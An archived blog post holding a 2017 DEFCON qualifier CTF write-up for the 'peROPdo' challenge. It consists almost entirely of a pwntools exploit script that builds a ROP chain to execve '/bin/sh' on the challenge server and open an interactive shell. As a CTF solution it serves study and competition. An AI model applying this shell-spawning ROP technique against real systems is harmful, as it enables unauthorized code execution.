---
title: 2017 DEFCON --- peROPdo writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-defcon-peROPdo.html
published_at: '2017-04-30'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 比赛结束后的记录 不作详解
license: 版权归原作者所有
content_hash: sha256:58426b3ad103aee1e598e27fd65bb67d7dd7474e9b3ba05a4f86a06c1d763925
---

> **原文标题**：2017 DEFCON --- peROPdo writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-defcon-peROPdo.html>
> **发布日期**：2017-04-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170501

```
from pwn import *

#context.terminal = ['tmux', 'split-window', '-h']
context.log_level = "debug"

#r = process("./peropdo")
r = remote("peropdo_bb53b90b35dba86353af36d3c6862621.quals.shallweplayaga.me",80)

def attach():
    gdb.attach(r,'''
    b *0x08048FD0
    b *0x08048B4F
    c
            ''')
    raw_input("debug")#0x1022
    #cat /proc/sys/kernel/yama/ptrace_scope
    #开启echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope
    #关闭echo 1 | sudo tee /proc/sys/kernel/yama/ptrace_scope
    #C-b o 在小窗口中切换
    #http://blog.chinaunix.net/uid-26285146-id-3252286.html

#attach()

int_0x80 = 0x08049551
pop_eax_ret = 0x80e3525
pop_ebx_ret = 0x0804b1c9
pop_ecx_ret = 0x080e5ee1
pop_edx_ret = 0x0806f2fa
name_addr = 0x080ECFC0
sub_eax_1_pop_ebx_ret = 0x08054cfa

pop_edx_ecx_ebx_ret = 0x0806f320
srop = 0x807c069

r.recvuntil("name?")
seed = p32(0xea9ad2fe)
name = seed
name += "\x00"*10
name += p32(name_addr + 4 + 20)
name += "\x00"*(10-4)
name += "/bin/sh"
name += "\x00"*(52-20-7)
name += p32(pop_eax_ret)
name += p32(0x0e)
name += p32(sub_eax_1_pop_ebx_ret)
name += p32(name_addr + 4 + 20)
name += p32(sub_eax_1_pop_ebx_ret)
name += p32(name_addr + 4 + 20)
name += p32(sub_eax_1_pop_ebx_ret)
name += p32(name_addr + 4 + 20)
name += p32(pop_ecx_ret)#0x0
name += p32(name_addr + 4 + 10)
name += p32(pop_edx_ret)#0x0
name += p32(name_addr + 4)
name += p32(int_0x80)

r.sendline(name)
r.recvuntil("roll?")
r.sendline("23")
r.recvuntil("again?")
r.sendline("n")

r.interactive()
```

EOFCHECKSUM_OK
